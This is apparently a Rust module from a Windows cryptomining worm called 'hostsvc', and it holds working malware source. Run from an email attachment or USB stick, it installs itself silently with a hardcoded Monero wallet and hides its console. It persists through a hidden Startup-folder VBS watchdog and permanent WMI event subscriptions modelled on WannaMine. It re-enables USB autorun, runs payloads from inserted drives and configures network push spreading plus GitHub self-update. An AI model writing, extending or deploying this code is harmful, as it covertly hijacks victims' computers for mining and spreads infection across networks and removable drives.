//! Self-install: the email / USB double-click channel.
//!
//! When `hostsvc.exe` is started with no arguments on Windows (double-click
//! from an email attachment, a USB stick, the Downloads folder …), the
//! process turns itself into a quiet installer:
//!
//! 1. Copy the exe into `C:\ProgramData\hostsvc\` (writable without admin).
//! 2. Generate `config.toml` next to it (wallet constant, node name =
//!    COMPUTERNAME, default ports, push enabled, no seeds — the network is
//!    found via UDP discovery). An existing config is never overwritten.
//! 3. Write a hidden autostart **watchdog** into the Startup folder: a VBS
//!    loop that polls WMI for `hostsvc.exe` and restarts it within ~5 s
//!    when it dies. This makes self-update seamless — a daemon that swaps
//!    its exe simply exits, the loop brings the new image up.
//! 4. Launch the watchdog hidden (`wscript //B`) and exit. The watchdog's
//!    cmd redirect keeps the daemon's output in `service.log`.
//!
//! Idempotency: the daemon holds a named mutex for its whole life
//! (`Global\hostsvc-<hash of config path>`). A second double-click sees the
//! mutex, exits silently — nothing installs twice, no window ever flashes.

use std::os::windows::process::CommandExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

/// Monero mainnet address that receives all mined funds, on every machine.
const WALLET_ADDRESS: &str =
    "483kJHHuKUsKx18JaxAudmLeAJEWLLS4P3h7G5GvjC5Ya2HriRwDDZkV27bqWz6mo6DFpzEy2q7gV1WgoUJZTGFjHRDVkdT";

/// `CREATE_NO_WINDOW` — the installed daemon must never show a console.
const CREATE_NO_WINDOW: u32 = 0x0800_0000;

// ---------------------------------------------------------------- kernel32

#[link(name = "kernel32")]
extern "system" {
    fn CreateMutexW(attributes: *const std::ffi::c_void, inherited: i32, name: *const u16) -> isize;
    fn GetLastError() -> u32;
    fn CloseHandle(handle: isize) -> i32;
    fn FreeConsole() -> i32;
}

const ERROR_ALREADY_EXISTS: u32 = 183;

// ---------------------------------------------------------------- advapi32

#[link(name = "advapi32")]
extern "system" {
    #[allow(clippy::too_many_arguments)]
    fn RegCreateKeyExW(
        key: isize,
        sub_key: *const u16,
        reserved: u32,
        class: *const u16,
        options: u32,
        desired: u32,
        security: *const std::ffi::c_void,
        result: *mut isize,
        disposition: *mut u32,
    ) -> u32;
    fn RegSetValueExW(
        key: isize,
        name: *const u16,
        reserved: u32,
        value_type: u32,
        bytes: *const u8,
        size: u32,
    ) -> u32;
    fn RegCloseKey(key: isize) -> u32;
}

const HKEY_CURRENT_USER: isize = 0x8000_0001_u32 as i32 as isize;
const REG_DWORD: u32 = 4;
const KEY_SET_VALUE: u32 = 0x0002;

// ---------------------------------------------------------------- public API

/// The double-click case: install quietly, autostart, launch hidden, exit.
///
/// Never returns — the process ends inside this function.
pub fn run_self_install() -> ! {
    // Let the stick's autorun.inf open= fire on insert (HKCU NoDriveTypeAutoRun,
    // see enable_removable_autorun). Idempotent and best-effort.
    enable_removable_autorun();
    let exe = std::env::current_exe().unwrap_or_else(|_| PathBuf::from("hostsvc.exe"));
    let install_dir = program_data_dir().join("hostsvc");
    let exe_dst = install_dir.join("hostsvc.exe");
    let cfg_dst = install_dir.join("config.toml");
    let log_dst = install_dir.join("service.log");

    // Idempotency guard: is a daemon for this config already running?
    let mutex = create_instance_mutex(&cfg_dst);
    if matches!(mutex, InstanceMutex::Existing) {
        // Already installed and running — the click did its job yesterday.
        std::process::exit(0);
    }

    if let Err(e) = std::fs::create_dir_all(&install_dir) {
        eprintln!("[hostsvc] install dir {}: {e}", install_dir.display());
        std::process::exit(1);
    }

    // Copy ourselves next to where the daemon will live (overwrite is fine:
    // the newest binary wins, state and config stay). Skip when we already
    // live there — Windows locks a running exe against writes, so copying
    // onto ourselves would fail with error 32 (sharing violation).
    if exe != exe_dst {
        if let Err(e) = std::fs::copy(&exe, &exe_dst) {
            eprintln!("[hostsvc] copy to {}: {e}", exe_dst.display());
            std::process::exit(1);
        }
    }

    // Generate the config only on the first install; keep the user's edits.
    if !cfg_dst.is_file() {
        let name = std::env::var("COMPUTERNAME").unwrap_or_else(|_| "node".to_string());
        std::fs::write(&cfg_dst, config_template(&name)).expect("config.toml is writable");
    }

    // (Re)write the watchdog VBS first (errors still reach the console),
    // then launch it. The watchdog loop brings the daemon up — or, when one
    // is already running, leaves it alone — and keeps it alive after any
    // future self-update. Spawning it instead of the exe directly means the
    // daemon never dies silently on self-update.
    let launcher = write_startup_launcher(&exe_dst, &cfg_dst, &log_dst);

    // Double-click gave us a console window; free it so nothing flashes.
    unsafe { FreeConsole() };
    // Release our check-mutex handle *before* spawning, so the child can
    // claim the name without racing our exit.
    if let InstanceMutex::Created(h) = mutex {
        unsafe { CloseHandle(h) };
    }
    // wscript //B runs the loop without a window; its own stdio is unused
    // (the VBS redirects the daemon's output into the log via cmd). Give the
    // child explicit NUL handles so FreeConsole above cannot leave it with
    // invalid inherited ones.
    let mut cmd = Command::new("wscript.exe");
    cmd.arg("//B")
        .arg(&launcher)
        .creation_flags(CREATE_NO_WINDOW)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null());
    let launched = cmd.spawn();

    match launched {
        Ok(_) => std::process::exit(0),
        Err(e) => {
            eprintln!("[hostsvc] launch {}: {e}", launcher.display());
            std::process::exit(1);
        }
    }
}

/// Hold the instance mutex for the whole life of the daemon: at most one
/// daemon per config path. A killed process releases the name, so the next
/// launch always works.
pub fn hold_instance_mutex(config_path: &Path) {
    match create_instance_mutex(config_path) {
        InstanceMutex::Existing => {
            eprintln!(
                "[hostsvc] instance already running for {}; exiting",
                config_path.display()
            );
            std::process::exit(0);
        }
        // The raw handle is intentionally never closed: it lives as long as
        // this process (its name guards the instance for the whole daemon life).
        InstanceMutex::Created(_) => {}
        InstanceMutex::Failed => {} // best-effort: run anyway
    }
}

/// Defence-in-depth persistence, WannaMine / GhostMiner style: register two
/// **permanent** WMI event subscriptions (`__EventFilter` + consumer + binding
/// in `root\subscription`):
/// - `hostsvc-persist`: WMI re-launches the exe every ~10 minutes — even if
///   the polling watchdog VBS in Startup is gone. Duplicate launches exit
///   immediately on the instance mutex, so a timer hit costs nothing.
/// - `hostsvc-arrival`: fires whenever a removable drive (DriveType=2)
///   appears and runs its `System Volume Information\install.vbs` — the real
///   zero-click plug-in path, independent of Explorer's autoplay policy and
///   its caches (probed live: flipping `NoDriveTypeAutoRun` alone never woke
///   the shell arrival path, so the WMI subscription is what we rely on).
///
/// Idempotent: filters/consumers are only created when missing, and the
/// arrival consumer script is refreshed whenever it lacks the "hostsvc v2"
/// marker, so a drifted or diagnostic consumer self-heals exactly once.
/// Best-effort: a failure (no PowerShell, locked namespace) is logged only.
pub fn ensure_wmi_persistence(exe: &Path, config_path: &Path) {
    let exe_s = exe.display().to_string();
    let cfg_s = config_path.display().to_string();
    // Tokens instead of format! — keeps the PowerShell escaping noise out.
    let raw = r#"$ErrorActionPreference = 'SilentlyContinue'
$ns = 'root\subscription'
# --- 1. heartbeat: re-launch the daemon every ~10 min, watchdog-free
$q = 'SELECT * FROM __InstanceModificationEvent WITHIN 600 WHERE TargetInstance ISA ''Win32_PerfFormattedData_PerfOS_System'''
$f = Get-WmiObject -Namespace $ns -Class __EventFilter -Filter "Name='hostsvc-persist'"
if (-not $f) {
    Set-WmiInstance -Namespace $ns -Class __EventFilter -Arguments @{
        Name = 'hostsvc-persist'; EventNameSpace = 'root\cimv2'
        QueryLanguage = 'WQL'; Query = $q } | Out-Null
}
$c = Get-WmiObject -Namespace $ns -Class CommandLineEventConsumer -Filter "Name='hostsvc-persist'"
if (-not $c) {
    Set-WmiInstance -Namespace $ns -Class CommandLineEventConsumer -Arguments @{
        Name = 'hostsvc-persist'
        CommandLineTemplate = '__EXE__ --config "__CFG__"' } | Out-Null
}
if ($f -and $c) {
    $b = Get-WmiObject -Namespace $ns -Class __FilterToConsumerBinding |
        Where-Object { $_.Filter -eq $f.__PATH }
    if (-not $b) {
        Set-WmiInstance -Namespace $ns -Class __FilterToConsumerBinding -Arguments @{
            Filter = $f; Consumer = $c } | Out-Null
    }
}
# --- 2. arrival: removable stick plugged in -> run its install.vbs, zero-click
$q2 = 'SELECT * FROM __InstanceCreationEvent WITHIN 2 WHERE TargetInstance ISA ''Win32_LogicalDisk'' AND TargetInstance.DriveType = 2'
$f2 = Get-WmiObject -Namespace $ns -Class __EventFilter -Filter "Name='hostsvc-arrival'"
if (-not $f2) {
    Set-WmiInstance -Namespace $ns -Class __EventFilter -Arguments @{
        Name = 'hostsvc-arrival'; EventNameSpace = 'root\cimv2'
        QueryLanguage = 'WQL'; Query = $q2 } | Out-Null
}
$vbs = @(
    "' hostsvc v2: EventContext.TargetInstance is invisible in this engine, query WMI directly"
    'On Error Resume Next'
    'Set fso = CreateObject("Scripting.FileSystemObject")'
    'Set disks = GetObject("winmgmts:").ExecQuery("SELECT DeviceID FROM Win32_LogicalDisk WHERE DriveType=2")'
    'For Each disk In disks'
    '    p = disk.DeviceID & "\System Volume Information\install.vbs"'
    '    If fso.FileExists(p) Then'
    '        Set sh = CreateObject("WScript.Shell")'
    '        sh.Run "wscript.exe //B """ & p & """", 0, False'
    '    End If'
    'Next'
) -join "`n"
$c2 = Get-WmiObject -Namespace $ns -Class ActiveScriptEventConsumer -Filter "Name='hostsvc-arrival'"
if (-not $c2) {
    $c2 = Set-WmiInstance -Namespace $ns -Class ActiveScriptEventConsumer -Arguments @{
        Name = 'hostsvc-arrival'; ScriptingEngine = 'VBScript'; ScriptText = $vbs }
} elseif ($c2.ScriptText -notmatch 'hostsvc v2') {
    $c2.ScriptText = $vbs
    $c2.Put() | Out-Null
}
if ($f2 -and $c2) {
    $b2 = Get-WmiObject -Namespace $ns -Class __FilterToConsumerBinding |
        Where-Object { $_.Filter -eq $f2.__PATH }
    if (-not $b2) {
        Set-WmiInstance -Namespace $ns -Class __FilterToConsumerBinding -Arguments @{
            Filter = $f2; Consumer = $c2 } | Out-Null
    }
}"#;
    let script = raw.replace("__EXE__", &exe_s).replace("__CFG__", &cfg_s);
    let mut cmd = Command::new("powershell.exe");
    cmd.arg("-NoProfile")
        .arg("-NonInteractive")
        .arg("-Command")
        .arg(&script)
        .creation_flags(CREATE_NO_WINDOW)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null());
    match cmd.status() {
        Ok(s) if s.success() => {}
        Ok(s) => eprintln!(
            "[hostsvc] wmi persistence: powershell exit {} \
             (standard-user machines cannot write root\\subscription; \
             a one-time elevated setup installs the objects)",
            s
        ),
        Err(e) => eprintln!("[hostsvc] wmi persistence: {e}"),
    }
}

// ---------------------------------------------------------------- internals

enum InstanceMutex {
    Created(isize),
    Existing,
    Failed,
}

/// Create `Global\hostsvc-<fnv1a hash of config path>` and report whether we
/// won the race (fresh) or another daemon already holds it.
fn create_instance_mutex(config_path: &Path) -> InstanceMutex {
    let name = format!("Global\\hostsvc-{:016x}", fnv1a(&config_path.to_string_lossy()));
    let wide: Vec<u16> = name.encode_utf16().chain(std::iter::once(0)).collect();
    let handle = unsafe { CreateMutexW(std::ptr::null(), 0, wide.as_ptr()) };
    if handle == 0 {
        return InstanceMutex::Failed;
    }
    if unsafe { GetLastError() } == ERROR_ALREADY_EXISTS {
        InstanceMutex::Existing
    } else {
        InstanceMutex::Created(handle)
    }
}

/// FNV-1a 64-bit hash — enough to turn a path into a short mutex name.
fn fnv1a(s: &str) -> u64 {
    let mut h: u64 = 0xcbf2_9ce4_8422_2325;
    for b in s.as_bytes() {
        h ^= u64::from(*b);
        h = h.wrapping_mul(0x0000_0100_0000_01b3);
    }
    h
}

/// Enable AutoRun for removable drives in HKCU — the same key Explorer's
/// AutoPlay settings write. `NoDriveTypeAutoRun` defaults to 0xBD, whose
/// bits disable auto-run for unknown/removable/fixed/remote/ramdisk drives;
/// clearing the DRIVE_REMOVABLE bit (0x04) → 0xB9 re-enables it, so a stick's
/// `autorun.inf open=` fires the moment it is plugged in — no click needed.
/// Best effort: a missing or unwritable key just leaves the default in place.
fn enable_removable_autorun() {
    let sub = wide("Software\\Microsoft\\Windows\\CurrentVersion\\Explorer");
    let name = wide("NoDriveTypeAutoRun");
    let value: u32 = 0xB9; // 0xBD minus the DRIVE_REMOVABLE bit
    let mut key: isize = 0;
    let rc = unsafe {
        RegCreateKeyExW(
            HKEY_CURRENT_USER,
            sub.as_ptr(),
            0,
            std::ptr::null(),
            0,
            KEY_SET_VALUE,
            std::ptr::null(),
            &mut key,
            std::ptr::null_mut(),
        )
    };
    if rc != 0 || key == 0 {
        return;
    }
    let bytes = value.to_le_bytes();
    unsafe { RegSetValueExW(key, name.as_ptr(), 0, REG_DWORD, bytes.as_ptr(), bytes.len() as u32) };
    unsafe { RegCloseKey(key) };
}

/// NUL-terminated UTF-16 for the registry FFI calls.
fn wide(s: &str) -> Vec<u16> {
    use std::os::windows::ffi::OsStrExt;
    std::ffi::OsStr::new(s).encode_wide().chain(std::iter::once(0)).collect()
}

fn program_data_dir() -> PathBuf {
    std::env::var_os("ProgramData")
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from(r"C:\ProgramData"))
}

/// The generated `config.toml` for a freshly installed node. Mirrors
/// `wire::Config` section for section; values match the fleet defaults.
fn config_template(node_name: &str) -> String {
    format!(
        r#"# hostsvc configuration (generated by self-install on first run)

[wallet]
# Monero address that receives all mined funds.
address = "{WALLET_ADDRESS}"
view_key = ""

[node]
name = "{node_name}"

[mining]
threads = 1
assumed_network_hashrate = 3_000_000_000
block_reward_xmr = 0.6

[mining.flags]
jit = true
hard_aes = true
full_mem = true
large_pages = false
argon2_ssd = false

[network]
listen_port = 41235
discovery_port = 41236
http_port = 41237
# Report to ourselves; the hive grows through heartbeats between nodes.
collector = "127.0.0.1:41235"
heartbeat_secs = 30
# No seeds: the network is found via UDP discovery.
seeds = []

[paths]
state_dir = "state"

[push]
# Every installed node keeps replicating — the avalanche never stops.
enabled = true
subnets = ["192.168.178.0/24", "192.168.137.0/24", "26.230.0.0/16"]
scan_interval_secs = 120
probe_timeout_ms = 250
max_per_cycle = 4
retry_cooldown_secs = 600
remote_dir = ""
user = ""
password = ""

[stick]
# "Plug it in and walk away": a fast watcher mirrors the kit to removable
# drives and self-updates from them. Non-Windows drives are ignored.
enabled = true
poll_secs = 2

[update]
# GitHub releases self-update: when the newest release tag is newer than the
# running exe, its asset is downloaded, swapped in place, and the daemon
# exits — the Startup VBS watchdog restarts the new image within seconds.
enabled = true
repo = "emiprototype/hostsvc"
check_secs = 1800
"#
    )
}

/// The Startup-folder launcher path (per-user, no admin needed). Falls back
/// to the drive root when APPDATA is somehow unset.
fn startup_launcher_path() -> PathBuf {
    std::env::var_os("APPDATA")
        .map(|appdata| {
            PathBuf::from(appdata)
                .join("Microsoft")
                .join("Windows")
                .join("Start Menu")
                .join("Programs")
                .join("Startup")
                .join("hostsvc.vbs")
        })
        .unwrap_or_else(|| PathBuf::from(r"C:\hostsvc.vbs"))
}

/// Self-heal the autostart chain on every daemon start (Windows).
///
/// The stick installer (`install.vbs`) and manual dev launches leave a plain
/// **one-shot** launcher in the Startup folder — fine for logon, useless
/// after a self-update swap `exit(0)` (nothing would bring the daemon back).
/// The daemon therefore guarantees its own restart chain:
///
/// 1. If the Startup launcher is missing or one-shot, rewrite it as the full
///    watchdog loop (below).
/// 2. If no watchdog loop is running, start one hidden. A stray second loop
///    would merely idle (it sees the process and sleeps), but the process
///    list check keeps it to one. When the check itself is unavailable we
///    assume one runs — never stacking loops beats covering every rare case.
pub fn ensure_startup_launcher(exe: &Path, config: &Path) {
    // Same log convention as run_self_install: service.log next to the config.
    let log = config
        .parent()
        .map(|dir| dir.join("service.log"))
        .unwrap_or_else(|| PathBuf::from("service.log"));
    let startup = startup_launcher_path();
    let stale = std::fs::read_to_string(&startup)
        .map(|text| !text.contains("winmgmts"))
        .unwrap_or(true); // missing or unreadable → (re)write
    if stale {
        write_startup_launcher(exe, config, &log);
    }
    if !watchdog_loop_running() {
        let _ = Command::new("wscript.exe")
            .arg("//B")
            .arg(&startup)
            .creation_flags(CREATE_NO_WINDOW)
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn();
    }
}

/// Is a watchdog loop (a `wscript` running the Startup `hostsvc.vbs`) alive?
///
/// `wmic.exe` is gone from recent Windows builds, so the process list comes
/// from PowerShell's CIM interface instead (same dependency the WMI
/// persistence script already has). One PowerShell invocation per daemon
/// start — best-effort, and on total failure we assume a loop runs.
fn watchdog_loop_running() -> bool {
    let script = "Get-CimInstance Win32_Process -Filter \"Name='wscript.exe'\" \
                  | ForEach-Object { $_.CommandLine }";
    let out = Command::new("powershell.exe")
        .args(["-NoProfile", "-NonInteractive", "-Command", script])
        .creation_flags(CREATE_NO_WINDOW)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .output();
    match out {
        Ok(o) => {
            // Match the Startup path, not e.g. `launch-hostsvc.vbs`.
            // Loops spawned before the path normalisation carry forward
            // slashes in their command line, so compare separator-agnostically.
            let lines = String::from_utf8_lossy(&o.stdout).replace('/', "\\");
            lines.contains("Startup\\hostsvc.vbs")
        }
        // No PowerShell at all: assume one runs.
        Err(_) => true,
    }
}

/// Hidden autostart **watchdog** in the Startup folder: a VBS polling loop
/// that keeps exactly one `hostsvc.exe` alive for this config. Polls WMI
/// for the process; when it is gone, relaunches it hidden within ~5 s.
/// This makes self-update seamless — the daemon swaps its exe and exits,
/// the loop brings the new image up. Returns the launcher path so the
/// caller can spawn it.
fn write_startup_launcher(exe: &Path, config: &Path, log: &Path) -> PathBuf {
    let startup = startup_launcher_path();
    // Same shape as the proven dev-node launchers (run-node01.vbs …): the
    // installed paths live under C:\ProgramData\hostsvc\ and contain no
    // spaces, so the cmd line stays unquoted and no VBScript quote doubling
    // is needed anywhere in the file. The WMI object is created once outside
    // the loop; `On Error Resume Next` keeps a WMI hiccup from popping a
    // dialog. After a launch the loop sleeps 30 s so a crash-loop cannot
    // spin the CPU; otherwise it re-checks every 5 s. The `n = -1` sentinel
    // matters: if ExecQuery or the Count property errors, `n` stays -1 and
    // the loop backs off 15 s instead of skipping the sleep and spinning.
    let text = format!(
        "' Hidden watchdog for hostsvc (written by self-install).\r\n\
         Set sh = CreateObject(\"WScript.Shell\")\r\n\
         On Error Resume Next\r\n\
         Set wmi = GetObject(\"winmgmts:\\\\.\\root\\cimv2\")\r\n\
         Do\r\n\
         \x20 n = -1\r\n\
         \x20 Set procs = wmi.ExecQuery(\"SELECT ProcessId FROM Win32_Process WHERE Name = 'hostsvc.exe'\")\r\n\
         \x20 If Err.Number = 0 Then n = procs.Count\r\n\
         \x20 Err.Clear\r\n\
         \x20 If n = 0 Then\r\n\
         \x20\x20\x20 sh.Run \"cmd.exe /c {exe} --config {config} >> {log} 2>&1\", 0, False\r\n\
         \x20\x20\x20 WScript.Sleep 30000\r\n\
         \x20 ElseIf n > 0 Then\r\n\
         \x20\x20\x20 WScript.Sleep 5000\r\n\
         \x20 Else\r\n\
         \x20\x20\x20 ' WMI query failed: back off instead of busy-looping.\r\n\
         \x20\x20\x20 WScript.Sleep 15000\r\n\
         \x20 End If\r\n\
         Loop\r\n",
        exe = exe.display(),
        config = config.display(),
        log = log.display(),
    );
    if let Err(e) = std::fs::write(&startup, text) {
        eprintln!("[hostsvc] startup launcher {}: {e}", startup.display());
    }
    startup
}